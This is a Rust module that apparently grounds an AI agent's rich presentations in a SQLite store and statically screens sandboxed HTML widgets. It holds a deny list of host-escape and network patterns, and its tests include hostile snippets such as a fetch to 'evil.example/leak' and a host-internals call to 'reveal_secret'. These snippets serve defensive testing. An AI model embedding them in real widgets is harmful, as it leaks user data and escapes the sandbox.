//! Dual-track Agent rich presentation validation, SQLite grounding and
//! sandboxed widget sanitization (`ui_present` + `ui_render_widget`).
//!
//! Track A (`ui_present`) validates structured declarative blocks and hydrates
//! every referenced `item_id` directly from SQLite in a single read snapshot,
//! automatically dropping hallucinated or soft-deleted items and never exposing
//! password plaintext.
//!
//! Track B (`ui_render_widget`) enforces strict size limits (64 KiB), static
//! security checks (no `<base>`, meta refresh, external script/stylesheet URLs,
//! `javascript:` URIs or host globals), and scopes the widget strictly to a
//! verified `allowedItemIds` subset.

use std::collections::{BTreeSet, HashMap};
use std::sync::Arc;

use chrono::SecondsFormat;
use iw_agent::PresentationPort;
use iw_domain::ids::ItemId;
use iw_domain::models::JsonMap;
use iw_domain::{IwError, Result};
use iw_storage::db::Db;
use iw_storage::{repositories, vault};
use serde_json::{json, Value};
use uuid::Uuid;

use crate::asset_preview::{
    best_asset_preview, model_summary_from_snapshot, snapshot_preview_from_row,
};

pub const MAX_BLOCKS_PER_PRESENTATION: usize = 12;
pub const MAX_ITEMS_PER_BLOCK: usize = 24;
pub const MAX_TABLE_COLUMNS: usize = 8;
pub const MAX_TABLE_ROWS: usize = 30;
pub const MAX_GRAPH_NODES: usize = 30;
pub const MAX_GRAPH_EDGES: usize = 60;
pub const MAX_WIDGET_TOTAL_BYTES: usize = 64 * 1024;
pub const MIN_WIDGET_HEIGHT: u64 = 120;
pub const MAX_WIDGET_HEIGHT: u64 = 900;

/// Desktop presentation port backed by the embedded SQLite database.
pub(crate) struct CorePresentationPort {
    db: Arc<Db>,
}

impl CorePresentationPort {
    #[must_use]
    pub(crate) fn new(db: Arc<Db>) -> Self {
        Self { db }
    }
}

impl crate::core::IwCore {
    /// Validate and ground a Track A declarative presentation against this core's database.
    pub fn validate_presentation(&self, arguments: &JsonMap) -> Result<Value> {
        validate_declarative_presentation(self.db(), arguments)
    }

    /// Validate, statically sanitize and scope a Track B sandboxed HTML widget.
    pub fn validate_widget(&self, arguments: &JsonMap) -> Result<Value> {
        validate_sandboxed_widget(self.db(), arguments)
    }
}

impl PresentationPort for CorePresentationPort {
    fn validate_presentation(&self, arguments: &JsonMap) -> Result<Value> {
        validate_declarative_presentation(&self.db, arguments)
    }

    fn validate_widget(&self, arguments: &JsonMap) -> Result<Value> {
        validate_sandboxed_widget(&self.db, arguments)
    }
}

/// Hydrate a batch of item ids into safe, non-secret `VerifiedItemSummary` JSON objects.
///
/// Unknown, malformed or soft-deleted item ids are omitted silently so a model
/// hallucination can never fabricate a clickable card or leak deleted items.
pub(crate) fn hydrate_verified_items(
    db: &Db,
    raw_ids: &[String],
) -> Result<HashMap<String, Value>> {
    let mut parsed_ids = Vec::new();
    let mut seen = BTreeSet::new();
    for raw in raw_ids {
        if let Ok(id) = ItemId::parse(raw, "item_id") {
            if seen.insert(id) {
                parsed_ids.push(id);
            }
        }
    }
    if parsed_ids.is_empty() {
        return Ok(HashMap::new());
    }

    db.snapshot(|conn| {
        let items = repositories::items_by_ids(conn, &parsed_ids, false)?;
        let active_ids: Vec<ItemId> = items.iter().map(|item| item.id()).collect();
        let sources_map = repositories::sources_for_items(conn, &active_ids)?;
        let assets_map = repositories::assets_for_items(conn, &active_ids)?;
        let secret_ids = vault::items_with_secret(conn, &active_ids)?;
        let item_snaps =
            iw_storage::snapshots::latest_primary_snapshots_for_items(conn, &active_ids)?;

        let mut hydrated = HashMap::with_capacity(items.len());
        for item in items {
            let id = item.id();
            let id_str = id.to_string();
            let source_kind = sources_map
                .get(&id)
                .and_then(|sources| sources.first())
                .map_or("text", |source| source.kind().as_str());
            let source_location = sources_map
                .get(&id)
                .and_then(|sources| sources.first())
                .and_then(|source| {
                    if source.kind() == iw_domain::enums::SourceKind::Url {
                        Some(source.uri().to_owned())
                    } else {
                        None
                    }
                });
            let asset_preview = assets_map
                .get(&id)
                .and_then(|assets| best_asset_preview(assets));
            let snapshot_preview = item_snaps.get(&id).map(snapshot_preview_from_row);
            let model_summary = item_snaps.get(&id).and_then(model_summary_from_snapshot);
            let has_secret = secret_ids.contains(&id);

            hydrated.insert(
                id_str.clone(),
                json!({
                    "itemId": id_str,
                    "title": item.title(),
                    "primaryType": item.primary_type().as_str(),
                    "format": item.format().map(|format| format.as_str()),
                    "category": item.category(),
                    "tags": item.tags(),
                    "sourceKind": source_kind,
                    "sourceUrl": source_location,
                    "hasSecret": has_secret,
                    "cloudPolicy": item.cloud_policy().as_str(),
                    "securityLevel": item.security_level().as_str(),
                    "updatedAt": item.updated_at().to_rfc3339_opts(SecondsFormat::Micros, false),
                    "assetPreview": asset_preview,
                    "snapshotPreview": snapshot_preview,
                    "modelSummary": model_summary,
                }),
            );
        }
        Ok(hydrated)
    })
}

/// Validate and hydrate a Track A declarative `AgentPresentation`.
pub fn validate_declarative_presentation(db: &Db, arguments: &JsonMap) -> Result<Value> {
    let title = optional_clipped(arguments.get("title"), 200);
    let subtitle = optional_clipped(arguments.get("subtitle"), 400);
    let layout = match arguments.get("layout").and_then(Value::as_str) {
        Some("grid") => "grid",
        Some("split") => "split",
        Some("stack") | None => "stack",
        Some(_) => {
            return Err(IwError::validation(
                "layout",
                "layout must be one of: stack, grid, split",
            ));
        }
    };
    let raw_blocks = arguments
        .get("blocks")
        .and_then(Value::as_array)
        .ok_or_else(|| IwError::validation("blocks", "blocks must be a non-empty array"))?;
    if raw_blocks.is_empty() || raw_blocks.len() > MAX_BLOCKS_PER_PRESENTATION {
        return Err(IwError::validation(
            "blocks",
            format!("blocks must contain between 1 and {MAX_BLOCKS_PER_PRESENTATION} items"),
        ));
    }

    // Collect every candidate item id across all blocks for one batched snapshot read.
    let mut candidate_ids = Vec::new();
    for block in raw_blocks {
        collect_item_ids_from_block(block, &mut candidate_ids);
    }
    let verified = hydrate_verified_items(db, &candidate_ids)?;

    let mut clean_blocks = Vec::with_capacity(raw_blocks.len());
    for raw_block in raw_blocks {
        if let Some(block) = sanitize_block(raw_block, &verified)? {
            clean_blocks.push(block);
        }
    }
    if clean_blocks.is_empty() {
        return Err(IwError::validation(
            "blocks",
            "presentation contained no valid blocks after verification",
        ));
    }

    let mut out = serde_json::Map::new();
    out.insert("schemaVersion".to_owned(), json!(1));
    if let Some(title) = title {
        out.insert("title".to_owned(), Value::String(title));
    }
    if let Some(subtitle) = subtitle {
        out.insert("subtitle".to_owned(), Value::String(subtitle));
    }
    out.insert("layout".to_owned(), Value::String(layout.to_owned()));
    out.insert("blocks".to_owned(), Value::Array(clean_blocks));
    Ok(Value::Object(out))
}

/// Validate, statically sanitize, and scope a Track B sandboxed HTML/CSS/JS widget.
pub fn validate_sandboxed_widget(db: &Db, arguments: &JsonMap) -> Result<Value> {
    let title = required_clipped(arguments.get("title"), "title", 160)?;
    let summary = required_clipped(arguments.get("summary"), "summary", 400)?;
    let html = arguments
        .get("html")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .ok_or_else(|| IwError::validation("html", "html must not be empty"))?;
    let css = arguments
        .get("css")
        .and_then(Value::as_str)
        .unwrap_or_default();
    let js = arguments
        .get("js")
        .and_then(Value::as_str)
        .unwrap_or_default();

    let total_bytes = html.len() + css.len() + js.len();
    if total_bytes > MAX_WIDGET_TOTAL_BYTES {
        return Err(IwError::validation(
            "widget",
            format!("widget code exceeds the {MAX_WIDGET_TOTAL_BYTES}-byte limit"),
        ));
    }

    check_widget_static_safety(html, css, js)?;

    let height = arguments
        .get("height")
        .and_then(Value::as_u64)
        .unwrap_or(360)
        .clamp(MIN_WIDGET_HEIGHT, MAX_WIDGET_HEIGHT);

    let raw_item_ids: Vec<String> = arguments
        .get("item_ids")
        .or_else(|| arguments.get("itemIds"))
        .and_then(Value::as_array)
        .map(|items| {
            items
                .iter()
                .filter_map(Value::as_str)
                .take(MAX_ITEMS_PER_BLOCK)
                .map(str::to_owned)
                .collect()
        })
        .unwrap_or_default();

    let verified = hydrate_verified_items(db, &raw_item_ids)?;
    let mut allowed_item_ids = Vec::new();
    let mut allowed_items = Vec::new();
    for raw in &raw_item_ids {
        if let Ok(id) = ItemId::parse(raw, "item_id") {
            let key = id.to_string();
            if let Some(item) = verified.get(&key) {
                if !allowed_item_ids.contains(&key) {
                    allowed_item_ids.push(key);
                    allowed_items.push(item.clone());
                }
            }
        }
    }

    let widget_id = Uuid::now_v7().to_string();
    Ok(json!({
        "schemaVersion": 1,
        "title": title,
        "layout": "stack",
        "blocks": [{
            "type": "widget_slot",
            "widgetId": widget_id,
            "title": title,
            "summary": summary,
            "runtime": "sandbox_html_v1",
            "payload": {
                "widgetId": widget_id,
                "title": title,
                "summary": summary,
                "html": html,
                "css": css,
                "js": js,
                "height": height,
                "allowedItemIds": allowed_item_ids,
                "allowedItems": allowed_items,
            }
        }]
    }))
}

/// Static pre-flight guard for Track B sandboxed widgets.
///
/// The iframe itself already enforces `sandbox="allow-scripts"` (opaque null
/// origin) and `default-src 'none'; connect-src 'none'`; this static pass adds
/// defense in depth before persisting or delivering code to the frontend.
pub fn check_widget_static_safety(html: &str, css: &str, js: &str) -> Result<()> {
    let combined_lower = format!("{html}\n{css}\n{js}").to_ascii_lowercase();
    let forbidden_patterns: &[(&str, &str)] = &[
        ("<base", "widget must not declare a <base> tag"),
        ("http-equiv=\"refresh\"", "widget must not use meta refresh"),
        ("http-equiv='refresh'", "widget must not use meta refresh"),
        (
            "__tauri_internals__",
            "widget must not reference host internals",
        ),
        ("__tauri__", "widget must not reference host internals"),
        ("javascript:", "widget must not use javascript: URLs"),
        ("document.cookie", "widget must not access cookies"),
        ("window.top", "widget must not access window.top"),
        ("window.open(", "widget must not open external popups"),
    ];
    for (pattern, reason) in forbidden_patterns {
        if combined_lower.contains(pattern) {
            return Err(IwError::validation("widget", *reason));
        }
    }
    // Reject external script/stylesheet/iframe/fetch URLs statically.
    let external_tag_patterns = [
        "<script src=\"http",
        "<script src='http",
        "<link href=\"http",
        "<link href='http",
        "<iframe",
        "fetch(\"http",
        "fetch('http",
        "xmlhttprequest",
        "websocket(",
    ];
    for pattern in external_tag_patterns {
        if combined_lower.contains(pattern) {
            return Err(IwError::validation(
                "widget",
                "widget must be strictly offline with no external network requests or nested frames",
            ));
        }
    }
    Ok(())
}

/// Synthesize a grounded Track A `AgentPresentation` when a run produced
/// citations (or deterministic answer) without calling `ui_present`.
pub(crate) fn build_fallback_presentation(
    db: &Db,
    query: &str,
    citations: &[JsonMap],
    live_hit_ids: &[String],
) -> Option<Value> {
    if citations.is_empty() {
        return None;
    }
    let live_set: BTreeSet<&str> = live_hit_ids.iter().map(String::as_str).collect();
    let mut item_ids = Vec::new();
    let mut snippets: HashMap<String, String> = HashMap::new();
    for citation in citations {
        if let Some(id) = citation.get("item_id").and_then(Value::as_str) {
            if !snippets.contains_key(id) {
                item_ids.push(id.to_owned());
                let snippet = citation
                    .get("snippet")
                    .and_then(Value::as_str)
                    .unwrap_or_default()
                    .chars()
                    .take(220)
                    .collect();
                snippets.insert(id.to_owned(), snippet);
            }
        }
    }
    let verified = hydrate_verified_items(db, &item_ids).ok()?;
    let mut cards = Vec::new();
    let mut new_count = 0usize;
    for id in &item_ids {
        if let Some(resolved) = verified.get(id) {
            let is_new = !live_set.is_empty() && !live_set.contains(id.as_str());
            if is_new {
                new_count += 1;
            }
            cards.push(json!({
                "itemId": id,
                "badge": if is_new { "Agent 新发现" } else { "关键依据" },
                "highlight": snippets.get(id).cloned().unwrap_or_default(),
                "resolved": resolved,
            }));
        }
    }
    if cards.is_empty() {
        return None;
    }

    let trimmed = query.trim();
    let followups = vec![
        json!({
            "label": "按时间线梳理",
            "query": format!("把「{trimmed}」相关资料按时间顺序整理并标出关键节点"),
            "intent": "expand"
        }),
        json!({
            "label": "对比异同",
            "query": format!("对比「{trimmed}」相关的不同记录，列出核心差异与结论"),
            "intent": "compare"
        }),
        json!({
            "label": "查找关联叙事",
            "query": format!("与「{trimmed}」相关的项目背景、叙事和关联信息有哪些？"),
            "intent": "refine"
        }),
    ];

    let mut blocks = Vec::new();
    if new_count > 0 {
        blocks.push(json!({
            "type": "metric_strip",
            "metrics": [
                { "label": "推荐依据", "value": format!("{} 条", cards.len()) },
                { "label": "补充新发现", "value": format!("{new_count} 条"), "hint": "实时检索未直接命中" }
            ]
        }));
    }
    blocks.push(json!({
        "type": "item_cards",
        "heading": "Agent 推荐结果",
        "display": "list",
        "items": cards,
    }));
    blocks.push(json!({
        "type": "followup_queries",
        "heading": "继续探索",
        "queries": followups,
    }));

    Some(json!({
        "schemaVersion": 1,
        "layout": "stack",
        "blocks": blocks,
    }))
}

fn collect_item_ids_from_block(block: &Value, out: &mut Vec<String>) {
    let Some(map) = block.as_object() else {
        return;
    };
    let push_list = |value: Option<&Value>, out: &mut Vec<String>| {
        if let Some(arr) = value.and_then(Value::as_array) {
            for item in arr {
                if let Some(id) = item.as_str() {
                    out.push(id.to_owned());
                }
            }
        }
    };
    push_list(map.get("itemIds").or_else(|| map.get("item_ids")), out);
    if let Some(items) = map.get("items").and_then(Value::as_array) {
        for entry in items {
            if let Some(id) = entry
                .get("itemId")
                .or_else(|| entry.get("item_id"))
                .and_then(Value::as_str)
            {
                out.push(id.to_owned());
            }
        }
    }
    if let Some(media) = map.get("media").and_then(Value::as_array) {
        for entry in media {
            if let Some(id) = entry
                .get("itemId")
                .or_else(|| entry.get("item_id"))
                .and_then(Value::as_str)
            {
                out.push(id.to_owned());
            }
        }
    }
    if let Some(rows) = map.get("rows").and_then(Value::as_array) {
        for row in rows {
            if let Some(id) = row
                .get("itemId")
                .or_else(|| row.get("item_id"))
                .and_then(Value::as_str)
            {
                out.push(id.to_owned());
            }
        }
    }
    if let Some(events) = map.get("events").and_then(Value::as_array) {
        for event in events {
            push_list(event.get("itemIds").or_else(|| event.get("item_ids")), out);
        }
    }
    if let Some(clusters) = map.get("clusters").and_then(Value::as_array) {
        for cluster in clusters {
            push_list(
                cluster.get("itemIds").or_else(|| cluster.get("item_ids")),
                out,
            );
        }
    }
    if let Some(nodes) = map.get("nodes").and_then(Value::as_array) {
        for node in nodes {
            if let Some(id) = node
                .get("itemId")
                .or_else(|| node.get("item_id"))
                .and_then(Value::as_str)
            {
                out.push(id.to_owned());
            }
        }
    }
}

fn sanitize_block(raw: &Value, verified: &HashMap<String, Value>) -> Result<Option<Value>> {
    let Some(map) = raw.as_object() else {
        return Ok(None);
    };
    let Some(kind) = map.get("type").and_then(Value::as_str) else {
        return Ok(None);
    };
    match kind {
        "callout" => {
            let body = required_clipped(map.get("body"), "body", 2_000)?;
            let tone = match map.get("tone").and_then(Value::as_str) {
                Some("insight") => "insight",
                Some("warning") => "warning",
                _ => "info",
            };
            let item_ids = filter_verified_ids(
                map.get("itemIds").or_else(|| map.get("item_ids")),
                verified,
                MAX_ITEMS_PER_BLOCK,
            );
            Ok(Some(json!({
                "type": "callout",
                "tone": tone,
                "title": optional_clipped(map.get("title"), 160),
                "body": body,
                "itemIds": item_ids,
            })))
        }
        "item_cards" => {
            let display = match map.get("display").and_then(Value::as_str) {
                Some("grid") => "grid",
                Some("gallery") => "gallery",
                Some("compact") => "compact",
                _ => "list",
            };
            let mut items = Vec::new();
            if let Some(raw_items) = map.get("items").and_then(Value::as_array) {
                for entry in raw_items.iter().take(MAX_ITEMS_PER_BLOCK) {
                    let Some(raw_id) = entry
                        .get("itemId")
                        .or_else(|| entry.get("item_id"))
                        .and_then(Value::as_str)
                    else {
                        continue;
                    };
                    let Ok(parsed) = ItemId::parse(raw_id, "item_id") else {
                        continue;
                    };
                    let canonical = parsed.to_string();
                    let Some(resolved) = verified.get(&canonical) else {
                        continue;
                    };
                    items.push(json!({
                        "itemId": canonical,
                        "reason": optional_clipped(entry.get("reason"), 300),
                        "highlight": optional_clipped(entry.get("highlight"), 400),
                        "badge": optional_clipped(entry.get("badge"), 40),
                        "resolved": resolved,
                    }));
                }
            }
            if items.is_empty() {
                return Ok(None);
            }
            Ok(Some(json!({
                "type": "item_cards",
                "heading": optional_clipped(map.get("heading"), 160),
                "display": display,
                "items": items,
            })))
        }
        "comparison_table" => {
            let columns: Vec<String> = map
                .get("columns")
                .and_then(Value::as_array)
                .map(|cols| {
                    cols.iter()
                        .filter_map(Value::as_str)
                        .take(MAX_TABLE_COLUMNS)
                        .map(|c| clip_str(c, 80))
                        .collect()
                })
                .unwrap_or_default();
            if columns.is_empty() {
                return Ok(None);
            }
            let mut rows = Vec::new();
            if let Some(raw_rows) = map.get("rows").and_then(Value::as_array) {
                for row in raw_rows.iter().take(MAX_TABLE_ROWS) {
                    let Some(label) = optional_clipped(row.get("label"), 120) else {
                        continue;
                    };
                    let item_id = row
                        .get("itemId")
                        .or_else(|| row.get("item_id"))
                        .and_then(Value::as_str)
                        .and_then(|raw| ItemId::parse(raw, "item_id").ok())
                        .map(|id| id.to_string())
                        .filter(|id| verified.contains_key(id));
                    let cells: Vec<String> = row
                        .get("cells")
                        .and_then(Value::as_array)
                        .map(|cells| {
                            cells
                                .iter()
                                .take(columns.len())
                                .map(|cell| match cell {
                                    Value::String(s) => clip_str(s, 300),
                                    Value::Number(n) => n.to_string(),
                                    Value::Bool(b) => b.to_string(),
                                    _ => String::new(),
                                })
                                .collect()
                        })
                        .unwrap_or_default();
                    rows.push(json!({
                        "label": label,
                        "itemId": item_id,
                        "cells": cells,
                    }));
                }
            }
            if rows.is_empty() {
                return Ok(None);
            }
            Ok(Some(json!({
                "type": "comparison_table",
                "heading": optional_clipped(map.get("heading"), 160),
                "columns": columns,
                "rows": rows,
            })))
        }
        "timeline" => {
            let mut events = Vec::new();
            if let Some(raw_events) = map.get("events").and_then(Value::as_array) {
                for event in raw_events.iter().take(MAX_ITEMS_PER_BLOCK) {
                    let Some(title) = optional_clipped(event.get("title"), 160) else {
                        continue;
                    };
                    let date_label = optional_clipped(
                        event.get("dateLabel").or_else(|| event.get("date_label")),
                        60,
                    )
                    .unwrap_or_default();
                    let summary = optional_clipped(event.get("summary"), 400).unwrap_or_default();
                    let item_ids = filter_verified_ids(
                        event.get("itemIds").or_else(|| event.get("item_ids")),
                        verified,
                        8,
                    );
                    events.push(json!({
                        "dateLabel": date_label,
                        "title": title,
                        "summary": summary,
                        "itemIds": item_ids,
                    }));
                }
            }
            if events.is_empty() {
                return Ok(None);
            }
            Ok(Some(json!({
                "type": "timeline",
                "heading": optional_clipped(map.get("heading"), 160),
                "events": events,
            })))
        }
        "gallery" => {
            let mut media = Vec::new();
            if let Some(raw_media) = map.get("media").and_then(Value::as_array) {
                for entry in raw_media.iter().take(MAX_ITEMS_PER_BLOCK) {
                    let Some(raw_id) = entry
                        .get("itemId")
                        .or_else(|| entry.get("item_id"))
                        .and_then(Value::as_str)
                    else {
                        continue;
                    };
                    let Ok(parsed) = ItemId::parse(raw_id, "item_id") else {
                        continue;
                    };
                    let canonical = parsed.to_string();
                    let Some(resolved) = verified.get(&canonical) else {
                        continue;
                    };
                    media.push(json!({
                        "itemId": canonical,
                        "caption": optional_clipped(entry.get("caption"), 200),
                        "resolved": resolved,
                    }));
                }
            }
            if media.is_empty() {
                return Ok(None);
            }
            Ok(Some(json!({
                "type": "gallery",
                "heading": optional_clipped(map.get("heading"), 160),
                "media": media,
            })))
        }
        "narrative_cluster" => {
            let mut clusters = Vec::new();
            if let Some(raw_clusters) = map.get("clusters").and_then(Value::as_array) {
                for cluster in raw_clusters.iter().take(12) {
                    let Some(title) = optional_clipped(cluster.get("title"), 160) else {
                        continue;
                    };
                    let item_ids = filter_verified_ids(
                        cluster.get("itemIds").or_else(|| cluster.get("item_ids")),
                        verified,
                        MAX_ITEMS_PER_BLOCK,
                    );
                    clusters.push(json!({
                        "narrativeId": optional_clipped(
                            cluster.get("narrativeId").or_else(|| cluster.get("narrative_id")),
                            64
                        ),
                        "title": title,
                        "purpose": optional_clipped(cluster.get("purpose"), 200),
                        "summary": optional_clipped(cluster.get("summary"), 500).unwrap_or_default(),
                        "itemIds": item_ids,
                    }));
                }
            }
            if clusters.is_empty() {
                return Ok(None);
            }
            Ok(Some(json!({
                "type": "narrative_cluster",
                "heading": optional_clipped(map.get("heading"), 160),
                "clusters": clusters,
            })))
        }
        "relation_map" => {
            let mut nodes = Vec::new();
            let mut node_ids = BTreeSet::new();
            if let Some(raw_nodes) = map.get("nodes").and_then(Value::as_array) {
                for node in raw_nodes.iter().take(MAX_GRAPH_NODES) {
                    let Some(id) = optional_clipped(node.get("id"), 64) else {
                        continue;
                    };
                    let Some(label) = optional_clipped(node.get("label"), 80) else {
                        continue;
                    };
                    let item_id = node
                        .get("itemId")
                        .or_else(|| node.get("item_id"))
                        .and_then(Value::as_str)
                        .and_then(|raw| ItemId::parse(raw, "item_id").ok())
                        .map(|parsed| parsed.to_string())
                        .filter(|canonical| verified.contains_key(canonical));
                    node_ids.insert(id.clone());
                    nodes.push(json!({
                        "id": id,
                        "label": label,
                        "itemId": item_id,
                        "group": optional_clipped(node.get("group"), 40),
                    }));
                }
            }
            if nodes.is_empty() {
                return Ok(None);
            }
            let mut edges = Vec::new();
            if let Some(raw_edges) = map.get("edges").and_then(Value::as_array) {
                for edge in raw_edges.iter().take(MAX_GRAPH_EDGES) {
                    let Some(from) = optional_clipped(edge.get("from"), 64) else {
                        continue;
                    };
                    let Some(to) = optional_clipped(edge.get("to"), 64) else {
                        continue;
                    };
                    if node_ids.contains(&from) && node_ids.contains(&to) {
                        edges.push(json!({
                            "from": from,
                            "to": to,
                            "label": optional_clipped(edge.get("label"), 60),
                        }));
                    }
                }
            }
            Ok(Some(json!({
                "type": "relation_map",
                "heading": optional_clipped(map.get("heading"), 160),
                "nodes": nodes,
                "edges": edges,
            })))
        }
        "metric_strip" => {
            let mut metrics = Vec::new();
            if let Some(raw_metrics) = map.get("metrics").and_then(Value::as_array) {
                for metric in raw_metrics.iter().take(8) {
                    let Some(label) = optional_clipped(metric.get("label"), 60) else {
                        continue;
                    };
                    let Some(value) = optional_clipped(metric.get("value"), 60) else {
                        continue;
                    };
                    metrics.push(json!({
                        "label": label,
                        "value": value,
                        "hint": optional_clipped(metric.get("hint"), 120),
                    }));
                }
            }
            if metrics.is_empty() {
                return Ok(None);
            }
            Ok(Some(json!({
                "type": "metric_strip",
                "metrics": metrics,
            })))
        }
        "followup_queries" => {
            let mut queries = Vec::new();
            if let Some(raw_queries) = map.get("queries").and_then(Value::as_array) {
                for entry in raw_queries.iter().take(8) {
                    let Some(query) = optional_clipped(entry.get("query"), 300) else {
                        continue;
                    };
                    let label = optional_clipped(entry.get("label"), 80)
                        .unwrap_or_else(|| clip_str(&query, 40));
                    let intent = match entry.get("intent").and_then(Value::as_str) {
                        Some("refine") => "refine",
                        Some("compare") => "compare",
                        _ => "expand",
                    };
                    queries.push(json!({
                        "label": label,
                        "query": query,
                        "intent": intent,
                    }));
                }
            }
            if queries.is_empty() {
                return Ok(None);
            }
            Ok(Some(json!({
                "type": "followup_queries",
                "heading": optional_clipped(map.get("heading"), 120),
                "queries": queries,
            })))
        }
        "widget_slot" => {
            // Track A may emit a placeholder slot; executable payloads must go through `ui_render_widget`.
            let title =
                optional_clipped(map.get("title"), 160).unwrap_or_else(|| "扩展视图".to_owned());
            let summary = optional_clipped(map.get("summary"), 400).unwrap_or_default();
            Ok(Some(json!({
                "type": "widget_slot",
                "widgetId": optional_clipped(map.get("widgetId"), 64)
                    .unwrap_or_else(|| Uuid::now_v7().to_string()),
                "title": title,
                "summary": summary,
                "runtime": "sandbox_html_v1",
            })))
        }
        _ => Ok(None),
    }
}

fn filter_verified_ids(
    value: Option<&Value>,
    verified: &HashMap<String, Value>,
    limit: usize,
) -> Vec<String> {
    let mut ids = Vec::new();
    let Some(arr) = value.and_then(Value::as_array) else {
        return ids;
    };
    for raw in arr {
        if ids.len() >= limit {
            break;
        }
        if let Some(text) = raw.as_str() {
            if let Ok(parsed) = ItemId::parse(text, "item_id") {
                let canonical = parsed.to_string();
                if verified.contains_key(&canonical) && !ids.contains(&canonical) {
                    ids.push(canonical);
                }
            }
        }
    }
    ids
}

fn clip_str(text: &str, max_chars: usize) -> String {
    text.trim().chars().take(max_chars).collect()
}

fn optional_clipped(value: Option<&Value>, max_chars: usize) -> Option<String> {
    value
        .and_then(Value::as_str)
        .map(|s| clip_str(s, max_chars))
        .filter(|s| !s.is_empty())
}

fn required_clipped(value: Option<&Value>, field: &str, max_chars: usize) -> Result<String> {
    optional_clipped(value, max_chars)
        .ok_or_else(|| IwError::validation(field, format!("{field} must not be empty")))
}

#[cfg(test)]
mod tests {
    use super::*;
    use iw_domain::enums::{CloudPolicy, ItemFormat, ItemType, SecurityLevel, SourceKind};
    use iw_domain::ids::{ItemId, SourceId};
    use iw_domain::models::{Item, Source};
    use iw_storage::db::Db;
    use iw_testkit::TempDataDir;

    fn seed_item(db: &Db, title: &str, format: Option<ItemFormat>) -> ItemId {
        let now = iw_domain::validate::utc_now();
        let item = Item::from_parts(
            ItemId::new_v7(),
            title,
            ItemType::Note,
            SecurityLevel::Normal,
            CloudPolicy::LocalOnly,
            1,
            now,
            now,
            None,
            None,
            Some("架构"),
            &[],
            format.map(|f| f.as_str()),
        )
        .expect("item");
        let id = item.id();
        let source =
            Source::new(SourceId::new_v7(), id, SourceKind::Text, "inline:test").expect("source");
        db.write(|tx| {
            repositories::insert_item(tx, &item)?;
            repositories::add_source(tx, &source)?;
            Ok(())
        })
        .expect("seed item");
        id
    }

    #[test]
    fn declarative_presentation_drops_hallucinated_ids_and_hydrates_verified_items() {
        let dir = TempDataDir::new();
        let db = Db::open(dir.path().join("infoworld.db")).expect("open db");
        let real_id = seed_item(&db, "架构评审纪要", Some(ItemFormat::Markdown));

        let mut args = JsonMap::new();
        args.insert("layout".to_owned(), json!("grid"));
        args.insert(
            "blocks".to_owned(),
            json!([
                {
                    "type": "item_cards",
                    "display": "grid",
                    "items": [
                        { "itemId": real_id.to_string(), "reason": "直接相关", "badge": "核心" },
                        { "itemId": "00000000-0000-4000-8000-000000000099", "reason": "幻觉" }
                    ]
                },
                {
                    "type": "followup_queries",
                    "queries": [{ "label": "按时间线查看", "query": "架构评审时间线" }]
                }
            ]),
        );

        let validated = validate_declarative_presentation(&db, &args).expect("validate");
        assert_eq!(validated["schemaVersion"], 1);
        assert_eq!(validated["layout"], "grid");
        let cards = validated["blocks"][0]["items"].as_array().expect("cards");
        assert_eq!(cards.len(), 1);
        assert_eq!(cards[0]["itemId"], real_id.to_string());
        assert_eq!(cards[0]["resolved"]["title"], "架构评审纪要");
        assert_eq!(cards[0]["resolved"]["format"], "markdown");
        assert_eq!(cards[0]["resolved"]["hasSecret"], false);
    }

    #[test]
    fn sandboxed_widget_rejects_host_escape_and_network_calls_and_scopes_items() {
        for hostile in [
            "<script>window.__TAURI_INTERNALS__.invoke('reveal_secret')</script>",
            "<script>fetch('https://evil.example/leak')</script>",
            "<base href='https://evil.example'>",
            "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example\">",
            "<a href=\"javascript:alert(1)\">x</a>",
            "<iframe src=\"https://evil.example\"></iframe>",
            "<script src=\"https://cdn.example/evil.js\"></script>",
        ] {
            assert!(
                check_widget_static_safety(hostile, "", "").is_err(),
                "must reject hostile widget snippet: {hostile}"
            );
        }

        let dir = TempDataDir::new();
        let db = Db::open(dir.path().join("infoworld.db")).expect("open db");
        let real_id = seed_item(&db, "预算数据表", Some(ItemFormat::Excel));
        let mut args = JsonMap::new();
        args.insert("title".to_owned(), json!("预算对比图"));
        args.insert("summary".to_owned(), json!("离线 SVG 柱状图"));
        args.insert("html".to_owned(), json!("<div id=\"app\">chart</div>"));
        args.insert("height".to_owned(), json!(1500));
        args.insert(
            "item_ids".to_owned(),
            json!([real_id.to_string(), "00000000-0000-4000-8000-000000000099"]),
        );

        let result = validate_sandboxed_widget(&db, &args).expect("safe widget");
        let payload = &result["blocks"][0]["payload"];
        assert_eq!(payload["height"], MAX_WIDGET_HEIGHT);
        let allowed = payload["allowedItemIds"].as_array().expect("allowed ids");
        assert_eq!(allowed.len(), 1);
        assert_eq!(allowed[0], real_id.to_string());
    }
}
